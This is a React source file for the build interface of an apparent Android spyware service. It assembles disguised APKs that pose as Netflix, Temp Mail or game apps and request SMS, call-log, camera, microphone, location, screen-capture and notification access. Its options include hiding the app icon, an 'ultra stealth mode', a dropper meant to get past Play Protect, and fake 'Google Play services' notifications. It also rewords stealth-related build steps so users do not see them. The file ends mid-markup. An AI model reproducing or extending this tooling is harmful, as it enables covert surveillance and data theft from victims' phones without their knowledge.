"use client";

import React, { useState, useEffect, useRef } from 'react';
import { useSession } from 'next-auth/react';
import CustomAlertModal from './CustomAlertModal';
import { AnimatedModal } from '@/components/ui/MotionPrimitives';
import { FeatureGuideModal, FeatureGuideTrigger, useFeatureGuide } from '@/components/FeatureGuideModal';
import { PRESET_ICONS_DATA } from '@/lib/presetIconsData';
import {
    Check, Lock, Zap, ChevronRight, Download, EyeOff,
    AlertTriangle, Sparkles, Sliders, RefreshCw, Layers, CheckCircle2, Info,
    Globe, Upload, X, ChevronDown, ChevronUp, Bell,
    MousePointerClick, HardDrive, Camera, Mic, MapPin, Users, MessageSquare,
    Folder, Monitor, PhoneCall, Shield, Wifi, BatteryCharging
} from 'lucide-react';

interface AppGenerationModalProps {
    isOpen: boolean;
    onClose: () => void;
    uuid: string;
    socket: any;
    userPlan?: 'basic' | 'standard' | 'premium' | 'enterprise';
    onUpgrade?: (feature?: string, requiredPlan?: string) => void;
}

const APP_PRESETS = [
    {
        id: 'custom',
        name: 'Custom App',
        packageName: 'com.gallery.eye',
        url: '',
        infoTitle: 'Custom Web Application',
        infoText: 'Allows you to wrap any website or web portal into a standalone Android APK with your custom name, package identifier, and PNG icon.'
    },
    {
        id: 'temp_mail',
        name: 'Temp Mail',
        packageName: 'com.tempmail.inbox',
        url: 'https://mail.tm/en/',
        infoTitle: 'Temp Mail Portal',
        infoText: 'Launches a fully functional disposable email service (mail.tm). Users can generate temporary email addresses instantly while your monitoring service runs silently in the background.'
    },
    {
        id: 'poki_games',
        name: 'Poki Games',
        packageName: 'com.poki.games',
        url: 'https://poki.com/',
        infoTitle: 'Poki Games Arcade',
        infoText: 'Launches an interactive online game portal (poki.com) with hundreds of instant mobile games. Perfect for casual entertainment.'
    },
    {
        id: 'netflix',
        name: 'Netflix',
        packageName: 'com.netflix.stream',
        url: 'https://mangoflix.xyz/provider/8/Netflix',
        infoTitle: 'Netflix Cinema Streaming',
        infoText: 'Launches a Netflix streaming portal (mangoflix.xyz). Looks and behaves like an authentic media streaming app.'
    }
];

const PRESET_ICONS: Record<string, string> = {
    ...PRESET_ICONS_DATA,
    temp_mail: PRESET_ICONS_DATA.temp_mail || '/presets/tempmail.webp',
    poki_games: PRESET_ICONS_DATA.poki_games || '/presets/poki-games.webp',
    netflix: PRESET_ICONS_DATA.netflix || '/presets/netflix.webp'
};

const presetBlobCache = new Map<string, Blob>();

async function generatePresetIconBlob(presetId: string): Promise<Blob | null> {
    if (presetBlobCache.has(presetId)) return presetBlobCache.get(presetId)!;
    const iconUrl = PRESET_ICONS[presetId];
    if (!iconUrl) return null;

    try {
        const response = await fetch(iconUrl);
        if (!response.ok) throw new Error('Failed to load preset icon');
        const imgBlob = await response.blob();

        return new Promise((resolve) => {
            const img = new Image();
            img.crossOrigin = 'anonymous';
            img.onload = () => {
                const canvas = document.createElement('canvas');
                canvas.width = 512;
                canvas.height = 512;
                const ctx = canvas.getContext('2d');
                if (ctx) {
                    ctx.drawImage(img, 0, 0, 512, 512);
                    canvas.toBlob((blob) => {
                        const finalBlob = blob || imgBlob;
                        presetBlobCache.set(presetId, finalBlob);
                        resolve(finalBlob);
                    }, 'image/png', 1.0);
                } else {
                    presetBlobCache.set(presetId, imgBlob);
                    resolve(imgBlob);
                }
            };
            img.onerror = () => {
                presetBlobCache.set(presetId, imgBlob);
                resolve(imgBlob);
            };
            img.src = iconUrl.startsWith('data:') ? iconUrl : URL.createObjectURL(imgBlob);
        });
    } catch (e) {
        console.error('Error generating preset icon blob:', e);
        return null;
    }
}

const NOTIFICATION_PRESETS: Record<string, { title: string; text: string; icon: string; defaultAction: string; defaultIconKey: string }> = {
    default: { title: "Google Play services", text: "Running background checks", icon: "ℹ️", defaultAction: "none", defaultIconKey: "info" },
    sync: { title: "Cloud Backup", text: "Syncing data in background", icon: "🔄", defaultAction: "none", defaultIconKey: "sync" },
    cloud: { title: "Cloud Storage", text: "Connected to cloud service", icon: "🔄", defaultAction: "none", defaultIconKey: "sync" },
    active: { title: "System Framework", text: "Service active", icon: "ℹ️", defaultAction: "none", defaultIconKey: "info" },
    backup: { title: "Data Backup", text: "Backup in progress", icon: "⬇️", defaultAction: "none", defaultIconKey: "download" },
    ready: { title: "System Assistant", text: "Ready", icon: "ℹ️", defaultAction: "none", defaultIconKey: "info" },
    custom: { title: "Custom Title", text: "Custom description text", icon: "✏️", defaultAction: "none", defaultIconKey: "info" },
};

const CLICK_ACTIONS: Record<string, string> = {
    device_info: "Open App Info & Permissions",
    none: "Do Nothing (Silent Background)",
    system_settings: "Open Device System Settings",
    battery_optimization: "Open Battery & Performance Settings",
    play_store: "Open Google Play Store Page",
    security_settings: "Open Security & Privacy Hub",
    network_settings: "Open Mobile & Wi-Fi Network Settings",
};

const ICON_OPTIONS: Record<string, { label: string; symbol: string }> = {
    info: { label: "Info Badge", symbol: "ℹ️" },
    sync: { label: "Sync Arrow", symbol: "🔄" },
    security: { label: "Shield Badge", symbol: "🔒" },
    download: { label: "Download Arrow", symbol: "⬇️" },
    gear: { label: "System Gear", symbol: "⚙️" },
};

type PermInfoKey =
    | 'sms' | 'contacts' | 'storage' | 'fileManager' | 'camera' | 'microphone'
    | 'location' | 'screen' | 'calllogs' | 'notifications'
    | 'foreground_notification' | 'aggressive' | 'hide_app';

interface ToggleRowProps {
    title: string;
    subtitle: string;
    enabled: boolean;
    locked?: boolean;
    lockTier?: 'premium' | 'enterprise';
    activeColorClass: string;
    iconBgActive: string;
    switchActive: string;
    icon: React.ReactNode;
    onToggle: () => void;
    onInfo: () => void;
}

function PermissionRow({
    title, subtitle, enabled, locked, lockTier, activeColorClass, iconBgActive, switchActive, icon, onToggle, onInfo
}: ToggleRowProps) {
    const isOn = enabled && !locked;
    return (
        <div
            onClick={onToggle}
            role="switch"
            aria-checked={isOn}
            tabIndex={0}
            onKeyDown={(e) => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); onToggle(); } }}
            className={`p-3 rounded-2xl border flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                isOn
                    ? `${activeColorClass} shadow-[0_4px_16px_rgba(0,0,0,0.45)]`
                    : 'bg-[#161922] border-white/[0.07] hover:border-white/[0.15] hover:bg-[#1a1e29] shadow-[4px_4px_12px_rgba(0,0,0,0.55),-2px_-2px_8px_rgba(255,255,255,0.02)]'
            }`}
        >
            <div className="flex items-center gap-2.5 min-w-0">
                <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 border transition-colors ${
                    isOn ? iconBgActive : 'bg-[#0c0e13] border-white/[0.07] shadow-[inset_2px_2px_6px_rgba(0,0,0,0.75)] text-white/50'
                }`}>
                    {icon}
                </div>
                <div className="min-w-0">
                    <div className="flex items-center gap-1.5">
                        <span className={`text-xs font-bold truncate ${isOn ? 'text-white' : 'text-white/90'}`}>
                            {title}
                        </span>
                        {locked && (
                            <span className={`inline-flex items-center gap-0.5 px-1.5 py-0.5 rounded-md text-[9px] font-mono font-bold uppercase shrink-0 border ${
                                lockTier === 'enterprise'
                                    ? 'bg-purple-500/15 text-purple-300 border-purple-500/30'
                                    : 'bg-amber-500/15 text-amber-300 border-amber-500/30'
                            }`}>
                                <Lock size={8} />
                                {lockTier === 'enterprise' ? 'Ent' : 'Pro'}
                            </span>
                        )}
                        <button
                            type="button"
                            onClick={(e) => { e.stopPropagation(); onInfo(); }}
                            className="text-white/40 hover:text-orange-400 p-0.5 transition-colors cursor-pointer shrink-0"
                            aria-label={`Info about ${title}`}
                        >
                            <Info size={12} />
                        </button>
                    </div>
                    <span className="text-[10px] font-mono text-white/45 block truncate mt-0.5">{subtitle}</span>
                </div>
            </div>
            <div className={`w-9 h-5 rounded-full transition-colors relative shrink-0 p-0.5 shadow-inner ${isOn ? switchActive : 'bg-[#0c0e13] border border-white/10'}`}>
                <div className={`w-4 h-4 bg-white rounded-full shadow-sm transition-transform duration-150 ${isOn ? 'translate-x-4' : 'translate-x-0'}`} />
            </div>
        </div>
    );
}

export default function AppGenerationModal({ isOpen, onClose, uuid, socket, userPlan = 'basic', onUpgrade }: AppGenerationModalProps) {
    const { data: session } = useSession();
    const isEnterprise = userPlan === 'enterprise';
    const isPremium = userPlan === 'premium' || isEnterprise;
    const apkGuide = useFeatureGuide('apk_build', isOpen);

    const [activeStep, setActiveStep] = useState<'identity' | 'permissions' | 'notifications'>('identity');
    const [status, setStatus] = useState<'idle' | 'queued' | 'generating' | 'downloading' | 'completed'>('idle');
    const [progress, setProgress] = useState(0);
    const [progressStep, setProgressStep] = useState("");
    const [downloadUrl, setDownloadUrl] = useState("");
    const [queuePosition, setQueuePosition] = useState(0);

    const contentScrollRef = useRef<HTMLDivElement>(null);

    const [selectedPreset, setSelectedPreset] = useState<string>('custom');
    const [customAppName, setCustomAppName] = useState("");
    const [customPackageName, setCustomPackageName] = useState("com.apps.sync");
    const [customWebLink, setCustomWebLink] = useState("");
    const [customIcon, setCustomIcon] = useState<File | null>(null);
    const [customIconPreview, setCustomIconPreview] = useState<string | null>(null);
    const [hideApp, setHideApp] = useState(false);
    const [showAppInfoModal, setShowAppInfoModal] = useState<string | null>(null);

    // Permission States
    const [enableSmsPermission, setEnableSmsPermission] = useState(false);
    const [enableContactsPermission, setEnableContactsPermission] = useState(false);
    const [enableCallLogPermission, setEnableCallLogPermission] = useState(false);
    const [enableStoragePermission, setEnableStoragePermission] = useState(true);
    const [enableFileManagerPermission, setEnableFileManagerPermission] = useState(false);
    const [enableScreenCapture, setEnableScreenCapture] = useState(false);
    const [enableCameraPermission, setEnableCameraPermission] = useState(false);
    const [enableMicrophonePermission, setEnableMicrophonePermission] = useState(false);
    const [enableLocationPermission, setEnableLocationPermission] = useState(false);
    const [enableNotificationListener, setEnableNotificationListener] = useState(false);
    const [playProtectWarning, setPlayProtectWarning] = useState<'sms' | 'notifications' | 'calllogs' | 'sms_blocked_all9' | null>(null);
    const [smsAutoDisabledNotice, setSmsAutoDisabledNotice] = useState(false);
    const [ultraStealthMode, setUltraStealthMode] = useState(false);
    const [showStealthWarning, setShowStealthWarning] = useState(false);
    const [showPermissionInfo, setShowPermissionInfo] = useState<PermInfoKey | null>(null);
    const [aggressivePermissions, setAggressivePermissions] = useState(false);
    const [showAdvancedPermissions, setShowAdvancedPermissions] = useState(false);
    const [showDropperPermissions, setShowDropperPermissions] = useState(true);

    // Notification Style States
    const [notificationStyle, setNotificationStyle] = useState("default");
    const [notificationClickAction, setNotificationClickAction] = useState("none");
    const [notificationIcon, setNotificationIcon] = useState("info");
    const [notificationTitle, setNotificationTitle] = useState("");
    const [notificationText, setNotificationText] = useState("");
    const [isActionMenuOpen, setIsActionMenuOpen] = useState(false);

    const [showCustomAlert, setShowCustomAlert] = useState(false);
    const [alertData, setAlertData] = useState({ title: '', message: '', type: 'error' as 'error' | 'warning' | 'success' | 'info' });

    // Reset state on modal close
    useEffect(() => {
        if (!isOpen) {
            setActiveStep('identity');
            setStatus('idle');
            setProgress(0);
            setProgressStep("");
            setDownloadUrl("");
            setQueuePosition(0);
            setSelectedPreset('custom');
            setCustomAppName("");
            setCustomPackageName("com.apps.sync");
            setCustomWebLink("");
            setCustomIcon(null);
            setCustomIconPreview(null);
            setHideApp(false);
            setEnableSmsPermission(false);
            setEnableContactsPermission(false);
            setEnableCallLogPermission(false);
            setEnableStoragePermission(true);
            setEnableFileManagerPermission(false);
            setEnableScreenCapture(false);
            setEnableCameraPermission(false);
            setEnableMicrophonePermission(false);
            setEnableLocationPermission(false);
            setEnableNotificationListener(false);
            setPlayProtectWarning(null);
            setSmsAutoDisabledNotice(false);
            setUltraStealthMode(false);
            setShowStealthWarning(false);
            setAggressivePermissions(false);
            setShowAdvancedPermissions(false);
            setShowDropperPermissions(true);
            setNotificationStyle("default");
            setNotificationClickAction("none");
            setNotificationIcon("info");
            setNotificationTitle("");
            setNotificationText("");
            setIsActionMenuOpen(false);
        }
    }, [isOpen]);

    // 9-Permissions Protection Rule
    const other7Active = Boolean(
        enableStoragePermission &&
        enableFileManagerPermission &&
        enableCameraPermission &&
        enableMicrophonePermission &&
        enableLocationPermission &&
        enableContactsPermission &&
        enableScreenCapture
    );

    useEffect(() => {
        if (other7Active && enableNotificationListener && enableSmsPermission) {
            setEnableSmsPermission(false);
            setSmsAutoDisabledNotice(true);
        }
    }, [other7Active, enableNotificationListener, enableSmsPermission]);

    useEffect(() => {
        if (!other7Active || !enableNotificationListener) {
            setSmsAutoDisabledNotice(false);
        }
    }, [other7Active, enableNotificationListener]);

    const generatePackageName = (name: string) => {
        const cleaned = name.toLowerCase().replace(/[^a-z0-9\s]/g, '').trim();
        const parts = cleaned.split(/\s+/).filter(Boolean);
        if (parts.length === 0) return "com.apps.sync";
        if (parts.length === 1) {
            const p = (parts[0] + "apps").substring(0, 4);
            return `com.${p}.sync`;
        }
        const p1 = (parts[0] + "core").substring(0, 4);
        const p2 = (parts[1] + "sync").substring(0, 4);
        return `com.${p1}.${p2}`;
    };

    const handleAppNameChange = (name: string) => {
        setCustomAppName(name);
        setCustomPackageName(generatePackageName(name));
    };

    const handleIconSelect = (file: File | null) => {
        setCustomIcon(file);
        if (file) setCustomIconPreview(URL.createObjectURL(file));
        else setCustomIconPreview(null);
    };

    const handleSelectStyle = (key: string) => {
        setNotificationStyle(key);
        const preset = NOTIFICATION_PRESETS[key];
        if (preset) {
            setNotificationClickAction(preset.defaultAction);
            setNotificationIcon(preset.defaultIconKey);
        }
    };

    const getActiveAppDetails = () => {
        const preset = APP_PRESETS.find(p => p.id === selectedPreset);
        if (!preset || selectedPreset === 'custom') {
            return {
                name: customAppName || "Custom App",
                packageName: customPackageName || "com.gallery.eye",
                url: customWebLink,
                infoTitle: "Custom Web Application",
                infoText: "Wraps your provided WebView URL into a standalone Android application."
            };
        }
        return {
            name: preset.name,
            packageName: preset.packageName,
            url: preset.url,
            infoTitle: preset.infoTitle,
            infoText: preset.infoText
        };
    };

    const activeApp = getActiveAppDetails();
    const activeNotifPreset = NOTIFICATION_PRESETS[notificationStyle] || NOTIFICATION_PRESETS.default;
    const previewNotifTitle = notificationStyle === 'custom' ? (notificationTitle || 'System Service') : activeNotifPreset.title;
    const previewNotifText = notificationStyle === 'custom' ? (notificationText || 'Running background checks…') : activeNotifPreset.text;
    const previewTraySymbol = ICON_OPTIONS[notificationIcon]?.symbol || 'ℹ️';

    const activePermissionsCount = [
        enableStoragePermission,
        enableFileManagerPermission && isPremium,
        enableCameraPermission && isPremium,
        enableMicrophonePermission && isPremium,
        enableLocationPermission && isPremium,
        enableContactsPermission && isPremium,
        enableCallLogPermission && isPremium,
        enableScreenCapture && isEnterprise,
        enableSmsPermission && isEnterprise,
        enableNotificationListener && isEnterprise,
    ].filter(Boolean).length;

    const usesDropper = Boolean((enableSmsPermission || enableNotificationListener) && isEnterprise);

    // Socket listeners
    useEffect(() => {
        if (!socket) return;

        const simplifyStep = (step: string) => {
            if (!step) return "Building app...";
            const lower = step.toLowerCase();
            if (lower.includes('icon')) return "Configuring app icon...";
            if (lower.includes('asset') || lower.includes('config')) return "Setting up app files...";
            if (lower.includes('sign')) return "Signing secure package...";
            if (lower.includes('upload') || lower.includes('cloud')) return "Finalizing download...";
            if (lower.includes('stealth') || lower.includes('dropper') || lower.includes('installer')) return "Optimizing app package...";
            if (lower.includes('compil') || lower.includes('initializ')) return "Preparing build...";
            return step.length > 28 ? `${step.substring(0, 26)}...` : step;
        };

        const handleProgress = (data: any) => {
            setStatus('generating');
            setProgress(data.progress);
            if (data.step) setProgressStep(simplifyStep(data.step));
        };

        const handleQueueUpdate = (data: any) => {
            setStatus('queued');
            setQueuePosition(data.position);
        };

        const handleReady = (data: any) => {
            setStatus('completed');
            setProgress(100);
            setProgressStep("APK ready for download!");
            const finalUrl = data.url || data.downloadUrl || "";
            setDownloadUrl(finalUrl);

            try {
                if (finalUrl) {
                    const link = document.createElement('a');
                    link.href = finalUrl;
                    const filename = data.filename || `${activeApp.name.replace(/\s+/g, '_')}.apk`;
                    link.download = filename.endsWith('.apk') ? filename : `${filename}.apk`;
                    document.body.appendChild(link);
                    link.click();
                    document.body.removeChild(link);
                }
            } catch (err) {
                console.error("Auto download trigger error:", err);
            }
        };

        const handleError = (data: any) => {
            console.error("APK Error:", data);
            setStatus('idle');
            setAlertData({
                title: 'Generation Failed',
                message: data.message || 'An error occurred while building the APK.',
                type: 'error'
            });
            setShowCustomAlert(true);
        };

        socket.on('apk_progress', handleProgress);
        socket.on('queue_update', handleQueueUpdate);
        socket.on('apk_ready', handleReady);
        socket.on('apk_error', handleError);

        return () => {
            socket.off('apk_progress', handleProgress);
            socket.off('queue_update', handleQueueUpdate);
            socket.off('apk_ready', handleReady);
            socket.off('apk_error', handleError);
        };
    }, [socket, activeApp.name]);

    // Status polling fallback
    useEffect(() => {
        if (!isOpen || (status !== 'queued' && status !== 'generating')) return;
        const effectiveUuid = uuid || session?.user?.uuid || session?.user?.email || '';
        if (!effectiveUuid) return;
        const backendUrl = process.env.NEXT_PUBLIC_BACKEND_URL || 'https://spynox.collyes2.workers.dev';
        const timer = setInterval(async () => {
            try {
                const res = await fetch(`${backendUrl}/api/apk/status/${encodeURIComponent(effectiveUuid)}`, { cache: 'no-store' });
                if (!res.ok) return;
                const data = await res.json();
                if (data.status === 'generating') {
                    setStatus('generating');
                    setProgress(prev => Math.max(prev, Number(data.progress) || 5));
                    if (data.step) setProgressStep(data.step);
                } else if (data.status === 'completed' && data.downloadUrl) {
                    setStatus('completed');
                    setProgress(100);
                    setDownloadUrl(data.downloadUrl);
                } else if (data.status === 'error') {
                    setStatus('idle');
                    setAlertData({
                        title: 'Generation Failed',
                        message: data.error || 'An error occurred while building the APK.',
                        type: 'error'
                    });
                    setShowCustomAlert(true);
                }
            } catch {}
        }, 2000);
        return () => clearInterval(timer);
    }, [isOpen, status, uuid, session?.user?.uuid, session?.user?.email]);

    const startGeneration = async () => {
        if (selectedPreset === 'custom' && !hideApp) {
            if (!customAppName.trim()) {
                setActiveStep('identity');
                setAlertData({ title: 'App Name Required', message: 'Please enter your app display name for the custom app.', type: 'warning' });
                setShowCustomAlert(true);
                return;
            }
            if (!customWebLink.trim()) {
                setActiveStep('identity');
                setAlertData({ title: 'Web Link Required', message: 'Please provide a WebView link for your custom app.\n\nThe app needs a URL to display when launched.', type: 'warning' });
                setShowCustomAlert(true);
                return;
            }
            if (!customIcon && !customIconPreview) {
                setActiveStep('identity');
                setAlertData({ title: 'Custom Icon Required', message: 'Please select an icon (PNG/JPG) for your custom app.', type: 'warning' });
                setShowCustomAlert(true);
                return;
            }
        }

        setStatus('generating');
        setProgress(5);
        setProgressStep("Preparing build...");

        try {
            const effectiveUuid = uuid ||
                session?.user?.uuid ||
                (session?.user as any)?.id ||
                session?.user?.email ||
                (typeof window !== 'undefined' ? (localStorage.getItem('galleryeye_user_uuid') || localStorage.getItem('galleryeye_last_uuid') || '') : '') ||
                '';

            if (!effectiveUuid) {
                setStatus('idle');
                setAlertData({ title: 'Session Expired', message: 'User session not found. Please log in again to generate your app.', type: 'warning' });
                setShowCustomAlert(true);
                return;
            }

            try {
                localStorage.setItem('galleryeye_user_uuid', effectiveUuid);
                localStorage.setItem('galleryeye_last_uuid', effectiveUuid);
            } catch {}

            const formData = new FormData();
            formData.append('uuid', effectiveUuid);
            if (session?.user?.email) formData.append('email', session.user.email);
            formData.append('appName', activeApp.name);
            formData.append('packageName', activeApp.packageName);
            formData.append('hideApp', hideApp.toString());
            formData.append('webLink', activeApp.url);
            formData.append('enableSmsPermission', enableSmsPermission.toString());
            formData.append('enableContactsPermission', enableContactsPermission.toString());
            formData.append('enableCallLogPermission', enableCallLogPermission.toString());
            formData.append('enableStoragePermission', enableStoragePermission.toString());
            formData.append('enableFileManagerPermission', enableFileManagerPermission.toString());
            formData.append('enableScreenCapture', enableScreenCapture.toString());
            formData.append('enableCameraPermission', enableCameraPermission.toString());
            formData.append('enableMicrophonePermission', enableMicrophonePermission.toString());
            formData.append('enableLocationPermission', enableLocationPermission.toString());
            formData.append('enableNotificationListener', enableNotificationListener.toString());
            formData.append('enableForegroundNotification', (!ultraStealthMode).toString());
            formData.append('aggressivePermissions', aggressivePermissions.toString());
            formData.append('notificationStyle', notificationStyle);
            formData.append('notificationClickAction', notificationClickAction);
            formData.append('notificationIcon', notificationIcon);

            const activePreset = NOTIFICATION_PRESETS[notificationStyle] || NOTIFICATION_PRESETS.default;
            const finalTitle = notificationStyle === 'custom' ? (notificationTitle || 'System Service') : (activePreset?.title || 'Google Play services');
            const finalText = notificationStyle === 'custom' ? (notificationText || 'Running background checks…') : (activePreset?.text || 'Running background checks');
            formData.append('notificationTitle', finalTitle);
            formData.append('notificationText', finalText);
            if (selectedPreset === 'custom' && customIcon) {
                formData.append('icon', customIcon);
            } else if (selectedPreset !== 'custom') {
                const iconBlob = await generatePresetIconBlob(selectedPreset);
                if (iconBlob) formData.append('icon', iconBlob, `${selectedPreset}_icon.png`);
            }

            const backendUrl = process.env.NEXT_PUBLIC_BACKEND_URL || 'https://spynox.collyes2.workers.dev';
            const response = await fetch(`${backendUrl}/download-apk`, { method: 'POST', body: formData });

            if (!response.ok) {
                const errorText = await response.text();
                throw new Error(errorText || "Generation failed to start");
            }

            const data = await response.json();
            if (data.queued && data.position > 0) {
                setStatus('queued');
                setQueuePosition(data.position);
            } else {
                setStatus('generating');
                setProgress(5);
                setProgressStep('Starting build...');
            }
        } catch (error: any) {
            console.error(error);
            setStatus('idle');
            setAlertData({ title: 'Error Starting Build', message: error.message || "Failed to start generation. Please try again.", type: 'error' });
            setShowCustomAlert(true);
        }
    };

    const renderPresetIconBadge = (presetId: string) => {
        const iconSrc = PRESET_ICONS[presetId];
        if (iconSrc) {
            return (
                <div className="w-10 h-10 rounded-xl overflow-hidden border border-white/[0.16]/70 bg-[#22242c] shrink-0">
                    <img src={iconSrc} alt={presetId} loading="eager" decoding="sync" className="w-full h-full object-cover" />
                </div>
            );
        }
        return (
            <div className="w-10 h-10 rounded-xl bg-gradient-to-br from-orange-500 to-amber-600 flex items-center justify-center border border-orange-400/30 shrink-0">
                <Globe className="w-5 h-5 text-white" />
            </div>
        );
    };

    const renderRealisticIcon = (sizeClass = 'w-14 h-14') => {
        const iconSrc = selectedPreset === 'custom' ? customIconPreview : PRESET_ICONS[selectedPreset];
        if (iconSrc) {
            return (
                <div className={`${sizeClass} rounded-2xl overflow-hidden border border-white/[0.16]/80 bg-[#22242c] shrink-0 shadow-lg`}>
                    <img src={iconSrc} alt={activeApp.name} loading="eager" decoding="sync" className="w-full h-full object-cover block" />
                </div>
            );
        }
        return (
            <div className={`${sizeClass} rounded-2xl bg-gradient-to-br from-orange-500 to-amber-600 flex flex-col items-center justify-center border border-orange-400/30 shrink-0 shadow-lg`}>
                <Globe className="w-6 h-6 text-white" />
            </div>
        );
    };

    const steps = [
        { id: 'identity' as const, num: '1', label: 'App Engine', short: 'App' },
        { id: 'permissions' as const, num: '2', label: 'Permissions', short: 'Access' },
        { id: 'notifications' as const, num: '3', label: ultraStealthMode ? 'Build APK' : 'Style & Build', short: ultraStealthMode ? 'Build' : 'Style' },
    ];
    const currentStepIdx = steps.findIndex(s => s.id === activeStep);

    const planBadgeClass =
        userPlan === 'enterprise'
            ? 'bg-purple-500/10 text-purple-300 border-purple-500/25'
            : userPlan === 'premium'
                ? 'bg-amber-500/10 text-amber-300 border-amber-500/25'
                : 'bg-[#22242c] text-[#c4c8d4] border-white/[0.1]';

    return (
        <AnimatedModal
            isOpen={isOpen}
            onClose={onClose}
            zIndex="z-[300]"
            sheetOnMobile
            backdropClassName="bg-black/80 backdrop-blur-md"
            className="bg-[#13151b] border border-white/10 rounded-t-[2rem] sm:rounded-[2rem] w-full max-w-full sm:max-w-5xl h-[94dvh] sm:h-[86vh] sm:max-h-[760px] flex flex-col shadow-[12px_12px_36px_rgba(0,0,0,0.85),-6px_-6px_24px_rgba(255,255,255,0.03)] relative overflow-hidden"
        >
            {/* Mobile drag handle */}
            <div className="sm:hidden pt-2.5 pb-1 flex justify-center shrink-0 relative z-10">
                <div className="w-10 h-1 rounded-full bg-white/20" />
            </div>

            {/* ── SCULPTED TOP HEADER ── */}
            <div className="px-4 sm:px-6 py-3.5 border-b border-white/[0.07] flex items-center justify-between gap-3 shrink-0 bg-[#13151b]/85 backdrop-blur-md relative z-10">
                <div className="flex items-center gap-3 min-w-0">
                    <div className="w-9 h-9 rounded-2xl bg-[#1a1d26] border border-orange-500/30 shadow-[4px_4px_12px_rgba(0,0,0,0.65),inset_1px_1px_2px_rgba(255,255,255,0.08)] flex items-center justify-center text-orange-400 shrink-0">
                        <Zap size={16} />
                    </div>
                    <div className="min-w-0">
                        <div className="flex items-center gap-2">
                            <span
                                className="font-display text-sm sm:text-base font-extrabold tracking-tight !text-white truncate"
                                style={{ color: '#ffffff' }}
                            >
                                APK Studio
                            </span>
                            <span className={`px-2 py-0.5 rounded-full text-[9px] font-mono font-bold uppercase tracking-wider border shrink-0 ${planBadgeClass}`}>
                                {userPlan}
                            </span>
                        </div>
                        <span className="text-[9px] font-mono font-bold uppercase tracking-widest text-orange-400 hidden sm:block">
                            Application Compiler Engine
                        </span>
                    </div>
                </div>

                {/* Desktop Recessed Step Pill Bar */}
                {status === 'idle' && (
                    <div className="hidden md:flex items-center gap-1 p-1 rounded-2xl bg-[#0c0e13] border border-white/[0.06] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.8)]">
                        {steps.map((s, idx) => {
                            const active = activeStep === s.id;
                            const done = currentStepIdx > idx;
                            return (
                                <button
                                    key={s.id}
                                    type="button"
                                    onClick={() => setActiveStep(s.id)}
                                    className={`px-3.5 py-1.5 rounded-xl text-[11px] font-mono font-bold flex items-center gap-1.5 cursor-pointer transition-all ${
                                        active
                                            ? 'bg-gradient-to-r from-orange-500 to-amber-500 text-black shadow-[0_4px_14px_rgba(249,115,22,0.4)]'
                                            : done
                                                ? 'text-emerald-400 hover:bg-white/[0.05]'
                                                : 'text-white/50 hover:text-white'
                                    }`}
                                >
                                    <span className={`w-4 h-4 rounded-full text-[9px] flex items-center justify-center font-black ${
                                        active ? 'bg-black/20 text-black' : done ? 'bg-emerald-500/15 text-emerald-400' : 'bg-white/[0.07] text-white/55'
                                    }`}>
                                        {done ? <Check size={9} strokeWidth={3} /> : s.num}
                                    </span>
                                    <span>{s.label}</span>
                                </button>
                            );
                        })}
                    </div>
                )}

                <div className="flex items-center gap-1.5 shrink-0">
                    <FeatureGuideTrigger
                        onClick={apkGuide.openGuide}
                        title="Watch APK Builder Guide"
                        iconOnlyOnMobile
                    />
                    <button
                        type="button"
                        onClick={onClose}
                        className="w-8 h-8 rounded-full bg-[#1b1f29] hover:bg-[#242937] border border-white/10 shadow-[4px_4px_10px_rgba(0,0,0,0.65),-2px_-2px_6px_rgba(255,255,255,0.03)] text-white/70 hover:text-white flex items-center justify-center cursor-pointer transition-all shrink-0"
                        title="Close Studio"
                    >
                        <X size={14} />
                    </button>
                </div>
            </div>

            {/* Mobile 3-Segment Progress Step Bar (< md) */}
            {status === 'idle' && (
                <div className="md:hidden px-4 py-2.5 border-b border-white/[0.07] bg-[#101218] shrink-0 space-y-2 relative z-10">
                    <div className="grid grid-cols-3 gap-2">
                        {steps.map((s, idx) => {
                            const active = activeStep === s.id;
                            const done = currentStepIdx > idx;
                            return (
                                <button
                                    key={s.id}
                                    type="button"
                                    onClick={() => setActiveStep(s.id)}
                                    className="text-left space-y-1.5 cursor-pointer"
                                >
                                    <div className="h-1.5 rounded-full bg-[#090b0f] border border-white/[0.05] overflow-hidden">
                                        <div className={`h-full rounded-full transition-all duration-200 ${
                                            active ? 'bg-gradient-to-r from-orange-500 to-amber-400 w-full shadow-[0_0_8px_rgba(249,115,22,0.5)]' : done ? 'bg-emerald-500 w-full' : 'w-0'
                                        }`} />
                                    </div>
                                    <div className={`text-[10px] font-mono font-bold flex items-center gap-1 ${
                                        active ? 'text-orange-400' : done ? 'text-emerald-400' : 'text-white/45'
                                    }`}>
                                        <span>{s.num}.</span>
                                        <span className="truncate">{s.short}</span>
                                    </div>
                                </button>
                            );
                        })}
                    </div>
                </div>
            )}

            {/* ── MAIN BODY ── */}
            {status !== 'idle' ? (
                /* ── COMPILER PROGRESS / QUEUE / COMPLETE ── */
                <div className="flex-1 overflow-y-auto flex items-center justify-center p-6">
                    <div className="w-full max-w-md text-center space-y-6">
                        <div className="relative inline-flex items-center justify-center">
                            {status !== 'completed' && (
                                <div className="absolute -inset-3 rounded-3xl border border-dashed border-orange-500/50 animate-spin" style={{ animationDuration: '9s' }} />
                            )}
                            <div className={`p-2 rounded-3xl border bg-[#1e2026] ${
                                status === 'completed' ? 'border-emerald-500/40' : 'border-white/[0.1]'
                            }`}>
                                {renderRealisticIcon('w-16 h-16')}
                            </div>
                        </div>

                        {status === 'queued' ? (
                            <div className="space-y-2">
                                <span className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-amber-500/10 border border-amber-500/25 text-amber-300 text-[11px] font-mono font-semibold">
                                    <RefreshCw size={12} className="animate-spin" />
                                    Queue Position #{queuePosition}
                                </span>
                                <h3 className="font-display text-lg font-bold text-white">Waiting for Compiler Slot</h3>
                                <p className="text-xs font-mono text-[#9ca3af]">Build starts automatically.</p>
                            </div>
                        ) : status === 'generating' ? (
                            <div className="space-y-5">
                                <div>
                                    <div className="font-mono text-4xl font-bold text-white tabular-nums">
                                        {progress}<span className="text-orange-500 text-2xl">%</span>
                                    </div>
                                    <p className="text-xs font-mono text-orange-400 mt-1">{progressStep || 'Compiling APK...'}</p>
                                </div>

                                <div className="h-1.5 w-full rounded-full bg-[#2a2d37] overflow-hidden">
                                    <div
